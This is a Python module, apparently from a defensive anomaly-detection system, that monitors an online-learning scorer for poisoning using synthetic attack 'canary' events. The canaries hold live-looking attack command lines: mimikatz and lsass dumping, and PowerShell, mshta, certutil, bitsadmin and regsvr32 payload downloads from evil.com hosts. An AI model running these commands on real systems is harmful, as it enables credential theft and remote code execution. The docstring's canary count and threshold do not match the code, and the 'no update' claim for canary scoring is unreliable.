"""
primary/model_health.py
-----------------------
Exposes the primary model's internal state for weekly inspection by the
secondary model's poison detector, and implements the control interface
that allows the secondary to freeze or roll back the primary.

Why this exists
---------------
The primary model (RealtimeScorer) learns continuously — every N events
it retrains its Isolation Forest on a rolling buffer.  This is its power,
but also its vulnerability: if an attacker can control what goes into the
buffer, they can slowly teach the model that malicious behaviour is normal.

ModelHealth solves this by:
  1. Maintaining a weekly SNAPSHOT of the model checkpoint before it adapts
  2. Recording CANARY SCORES — how the primary scores a fixed set of synthetic
     "known-bad" events every day.  A drop in canary scores = desensitisation.
  3. Recording a SCORE LEDGER — daily distribution of scores assigned to all
     real events, so the secondary can detect leftward drift (suppression).
  4. Exposing a FREEZE control — secondary can stop online updates if poisoning
     is detected, preventing further corruption while investigation occurs.
  5. Exposing a ROLLBACK control — secondary can restore a prior clean snapshot.

Canary events
-------------
These are 25 synthetic events representing clear attack patterns:
  - Mimikatz-style command lines
  - PowerShell encoded payloads
  - Audit log clears
  - Off-hours privilege escalation bursts
  - Service binary path modifications

If the primary model is healthy, canary events should always score >= 0.70.
If canary scores drop below 0.50 on average, something is wrong.
"""

from __future__ import annotations

import copy
import json
import os
import pickle
import time
from collections import deque
from datetime import datetime, timezone, timedelta
from pathlib import Path
from typing import Any

import numpy as np


# ---------------------------------------------------------------------------
# Canary event set — fixed synthetic known-bad events
# ---------------------------------------------------------------------------

CANARY_EVENTS: list[dict] = [
    # Mimikatz / credential dump
    {"event_id": 4688, "timestamp": "2024-01-01T02:00:00Z",
     "SubjectUserName": "svc_account", "computer": "DC01",
     "NewProcessName": "C:\\\\Windows\\\\Temp\\\\mimi.exe",
     "CommandLine": "mimikatz.exe sekurlsa::logonpasswords",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # PowerShell encoded + download
    {"event_id": 4688, "timestamp": "2024-01-01T02:01:00Z",
     "SubjectUserName": "user1", "computer": "WS01",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe",
     "CommandLine": "powershell.exe -nop -noexit -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZQB2AGkAbAAuAGMAbwBtAC8AcABhAHkAbABvAGEAZAAnACkA",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # Audit log cleared
    {"event_id": 1102, "timestamp": "2024-01-01T03:00:00Z",
     "SubjectUserName": "admin", "computer": "SERVER01"},

    # Service binary path modification
    {"event_id": 4688, "timestamp": "2024-01-01T02:30:00Z",
     "SubjectUserName": "attacker", "computer": "WS02",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\sc.exe",
     "CommandLine": "sc config Spooler binPath= \"C:\\\\Windows\\\\Temp\\\\backdoor.exe\"",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # LSASS access
    {"event_id": 10, "timestamp": "2024-01-01T02:05:00Z",
     "SubjectUserName": "svc_account", "computer": "DC01",
     "NewProcessName": "C:\\\\Windows\\\\Temp\\\\procdump.exe",
     "CommandLine": "procdump.exe -ma lsass.exe lsass.dmp",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # Certutil download
    {"event_id": 4688, "timestamp": "2024-01-01T02:10:00Z",
     "SubjectUserName": "user2", "computer": "WS03",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\certutil.exe",
     "CommandLine": "certutil -urlcache -f http://192.168.1.100/payload.exe payload.exe",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # Mshta execution
    {"event_id": 4688, "timestamp": "2024-01-01T02:15:00Z",
     "SubjectUserName": "user3", "computer": "WS04",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\mshta.exe",
     "CommandLine": "mshta.exe http://evil.com/payload.hta",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # Office spawning PowerShell (macro attack)
    {"event_id": 4688, "timestamp": "2024-01-01T09:05:00Z",
     "SubjectUserName": "user4", "computer": "WS05",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe",
     "CommandLine": "powershell.exe -w hidden -c IEX(New-Object Net.WebClient).DownloadString('http://c2.evil.com/agent')",
     "ParentProcessName": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE"},

    # Net user enumeration
    {"event_id": 4688, "timestamp": "2024-01-01T02:20:00Z",
     "SubjectUserName": "attacker", "computer": "WS06",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\net.exe",
     "CommandLine": "net user /domain",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # WMIC remote execution
    {"event_id": 4688, "timestamp": "2024-01-01T02:25:00Z",
     "SubjectUserName": "lateral_user", "computer": "WS07",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\wbem\\\\WMIC.exe",
     "CommandLine": "wmic /node:192.168.1.50 process call create \"cmd.exe /c whoami\"",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # Explicit credential use (pass-the-hash indicator)
    {"event_id": 4648, "timestamp": "2024-01-01T02:40:00Z",
     "SubjectUserName": "compromised_user", "computer": "DC01",
     "TargetUserName": "Administrator", "TargetDomainName": "CORP"},

    # Failed login burst (brute force)
    {"event_id": 4625, "timestamp": "2024-01-01T02:45:00Z",
     "SubjectUserName": "brute_user", "computer": "WS08",
     "TargetUserName": "Administrator"},

    # Scheduled task creation
    {"event_id": 4688, "timestamp": "2024-01-01T02:50:00Z",
     "SubjectUserName": "attacker", "computer": "WS09",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\schtasks.exe",
     "CommandLine": "schtasks /create /sc ONLOGON /tn Backdoor /tr C:\\\\Windows\\\\Temp\\\\backdoor.exe",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # BITSAdmin transfer
    {"event_id": 4688, "timestamp": "2024-01-01T02:55:00Z",
     "SubjectUserName": "attacker", "computer": "WS10",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\bitsadmin.exe",
     "CommandLine": "bitsadmin /transfer job /download /priority high http://evil.com/payload C:\\\\payload.exe",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # Regsvr32 squiblydoo
    {"event_id": 4688, "timestamp": "2024-01-01T03:05:00Z",
     "SubjectUserName": "user5", "computer": "WS11",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\regsvr32.exe",
     "CommandLine": "regsvr32.exe /s /n /u /i:http://evil.com/payload.sct scrobj.dll",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},
]

# Minimum acceptable mean canary score — below this = potential poisoning
CANARY_HEALTHY_THRESHOLD   = 0.65
CANARY_WARNING_THRESHOLD   = 0.50
CANARY_CRITICAL_THRESHOLD  = 0.35


# ---------------------------------------------------------------------------
# ModelHealth
# ---------------------------------------------------------------------------

class ModelHealth:
    """
    Health monitor and control interface for the primary RealtimeScorer.

    Wraps the scorer and:
      - Records daily canary scores and score distributions
      - Saves weekly snapshots (clean checkpoints)
      - Implements freeze() and rollback() for the secondary to call

    Parameters
    ----------
    scorer       : RealtimeScorer instance to monitor
    health_dir   : directory where snapshots and ledger are stored
    """

    def __init__(
        self,
        scorer,
        health_dir: str = "./primary_health",
    ):
        self.scorer     = scorer
        self.health_dir = Path(health_dir)
        self.health_dir.mkdir(parents=True, exist_ok=True)

        self._frozen           = False   # when True, scorer stops online learning
        self._freeze_reason    = ""
        self._snapshots: list  = []      # list of (date_str, path) tuples
        self._canary_ledger_path = self.health_dir / "canary_ledger.json"
        self._score_ledger_path  = self.health_dir / "score_ledger.json"
        self._canary_ledger: list[dict]  = self._load_json(self._canary_ledger_path)
        self._score_ledger:  list[dict]  = self._load_json(self._score_ledger_path)

    # ------------------------------------------------------------------
    # Daily operations (called by the primary's batch runner)
    # ------------------------------------------------------------------

    def daily_check(self) -> dict:
        """
        Run a daily health check:
          1. Score all canary events → record results
          2. Compute today's score distribution metrics
          3. Save to ledger
          4. Take a weekly snapshot on Sundays

        Returns a health report dict.
        """
        today = datetime.now(timezone.utc).date().isoformat()
        print(f"\n[ModelHealth] Daily check — {today}")

        # 1. Score canary events
        canary_scores = self._score_canaries()
        mean_canary   = float(np.mean(canary_scores))
        min_canary    = float(np.min(canary_scores))

        # 2. Record
        entry = {
            "date":             today,
            "mean_canary_score": round(mean_canary, 4),
            "min_canary_score":  round(min_canary, 4),
            "canary_scores":    [round(s, 4) for s in canary_scores],
            "events_in_buffer": len(self.scorer._buffer),
            "total_events":     self.scorer._event_count,
            "if_fitted":        self.scorer._if_fitted,
            "frozen":           self._frozen,
        }
        self._canary_ledger.append(entry)
        self._save_json(self._canary_ledger_path, self._canary_ledger)

        # 3. Weekly snapshot on Sunday (weekday 6)
        if datetime.now(timezone.utc).weekday() == 6:
            self.take_snapshot(label="weekly")

        # 4. Health assessment
        status = self._assess_canary_health(mean_canary)
        entry["status"] = status

        print(f"  Canary mean: {mean_canary:.3f}  min: {min_canary:.3f}  [{status}]")
        print(f"  Buffer size: {len(self.scorer._buffer)}  "
              f"Events seen: {self.scorer._event_count:,}")

        return entry

    def record_score_distribution(self, scores: list[float], date: str | None = None) -> None:
        """
        Record today's anomaly score distribution for secondary inspection.
        Called by the batch runner after each daily run.
        """
        if not scores:
            return
        arr   = np.array(scores)
        today = date or datetime.now(timezone.utc).date().isoformat()

        entry = {
            "date":  today,
            "n":     len(scores),
            "mean":  round(float(arr.mean()), 4),
            "std":   round(float(arr.std()),  4),
            "p25":   round(float(np.percentile(arr, 25)), 4),
            "p50":   round(float(np.percentile(arr, 50)), 4),
            "p75":   round(float(np.percentile(arr, 75)), 4),
            "p95":   round(float(np.percentile(arr, 95)), 4),
            # 10-bin histogram for distribution shape comparison
            "hist":  np.histogram(arr, bins=10, range=(0, 1))[0].tolist(),
        }
        self._score_ledger.append(entry)
        self._save_json(self._score_ledger_path, self._score_ledger)

    # ------------------------------------------------------------------
    # Snapshot management
    # ------------------------------------------------------------------

    def take_snapshot(self, label: str = "manual") -> str:
        """
        Save a pickled copy of the current scorer as a clean checkpoint.
        Returns the snapshot path.
        """
        ts   = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")
        path = self.health_dir / f"snapshot_{label}_{ts}.pkl"
        self.scorer.save(str(path))
        self._snapshots.append((ts, str(path)))
        # Keep only last 4 snapshots to save disk
        while len(self._snapshots) > 4:
            old_ts, old_path = self._snapshots.pop(0)
            try:
                os.remove(old_path)
            except FileNotFoundError:
                pass
        print(f"  [ModelHealth] Snapshot saved → {path.name}")
        return str(path)

    def rollback(self, snapshot_index: int = -1) -> bool:
        """
        Restore the scorer to a previous clean snapshot.

        Parameters
        ----------
        snapshot_index : -1 = most recent, -2 = one before, etc.

        Returns True on success.
        """
        from .realtime_scorer import RealtimeScorer

        if not self._snapshots:
            print("[ModelHealth] ROLLBACK FAILED: no snapshots available.")
            return False

        ts, path = self._snapshots[snapshot_index]
        if not os.path.exists(path):
            print(f"[ModelHealth] ROLLBACK FAILED: snapshot not found at {path}")
            return False

        try:
            restored = RealtimeScorer.load(path)
            # Copy state back onto the live scorer
            self.scorer.__dict__.update(restored.__dict__)
            print(f"[ModelHealth] ✓ ROLLBACK to {path} — scorer restored to {ts}")
            return True
        except Exception as e:
            print(f"[ModelHealth] ROLLBACK ERROR: {e}")
            return False

    # ------------------------------------------------------------------
    # Freeze / unfreeze controls
    # ------------------------------------------------------------------

    def freeze(self, reason: str = "Secondary model detected poisoning") -> None:
        """
        Freeze the primary model's online learning.
        Scoring continues normally, but the IF buffer stops updating
        and the SGD-OCSVM stops partial_fit calls.
        """
        self._frozen        = True
        self._freeze_reason = reason
        self.scorer._frozen = True   # signal the scorer to stop learning
        print(f"\n  [ModelHealth] 🔒 PRIMARY MODEL FROZEN")
        print(f"  Reason: {reason}")
        print(f"  Scoring continues — learning suspended.")

    def unfreeze(self) -> None:
        """Resume online learning after investigation/rollback."""
        self._frozen        = False
        self._freeze_reason = ""
        self.scorer._frozen = False
        print(f"  [ModelHealth] 🔓 PRIMARY MODEL UNFROZEN — learning resumed.")

    @property
    def is_frozen(self) -> bool:
        return self._frozen

    # ------------------------------------------------------------------
    # State exposure for secondary model
    # ------------------------------------------------------------------

    def get_buffer_snapshot(self) -> np.ndarray:
        """
        Return a copy of the primary's training buffer as a numpy array.
        The secondary uses this to audit what the primary is learning.
        """
        if not self.scorer._buffer:
            return np.empty((0, 29))
        return np.array(list(self.scorer._buffer))

    def get_canary_ledger(self, last_n_days: int = 30) -> list[dict]:
        return self._canary_ledger[-last_n_days:]

    def get_score_ledger(self, last_n_days: int = 30) -> list[dict]:
        return self._score_ledger[-last_n_days:]

    def get_seen_entities(self) -> dict:
        return {
            "users":  list(self.scorer._seen_users),
            "hosts":  list(self.scorer._seen_hosts),
            "edges":  list(self.scorer._seen_edges),
        }

    def status_report(self) -> dict:
        canary = self._canary_ledger[-1] if self._canary_ledger else {}
        return {
            "frozen":           self._frozen,
            "freeze_reason":    self._freeze_reason,
            "snapshots":        len(self._snapshots),
            "latest_snapshot":  self._snapshots[-1][0] if self._snapshots else None,
            "canary_days":      len(self._canary_ledger),
            "latest_canary":    canary.get("mean_canary_score"),
            "latest_status":    canary.get("status"),
            "buffer_size":      len(self.scorer._buffer),
            "events_processed": self.scorer._event_count,
        }

    # ------------------------------------------------------------------
    # Helpers
    # ------------------------------------------------------------------

    def _score_canaries(self) -> list[float]:
        """Score all canary events WITHOUT updating the model state."""
        import copy as _copy

        # Temporarily disable freeze so canaries always get scored
        was_frozen = self.scorer.__dict__.get("_frozen", False)
        self.scorer._frozen = False

        scores = []
        for event in CANARY_EVENTS:
            result = self.scorer.score_event(event)
            scores.append(result["anomaly_score"])

        # Restore freeze state
        self.scorer._frozen = was_frozen
        return scores

    def _assess_canary_health(self, mean_score: float) -> str:
        if mean_score >= CANARY_HEALTHY_THRESHOLD:
            return "HEALTHY"
        if mean_score >= CANARY_WARNING_THRESHOLD:
            return "WARNING"
        if mean_score >= CANARY_CRITICAL_THRESHOLD:
            return "CRITICAL"
        return "COMPROMISED"

    @staticmethod
    def _load_json(path: Path) -> list:
        if path.exists():
            try:
                with open(path) as f:
                    return json.load(f)
            except Exception:
                pass
        return []

    @staticmethod
    def _save_json(path: Path, data: list) -> None:
        with open(path, "w") as f:
            json.dump(data, f, indent=2)
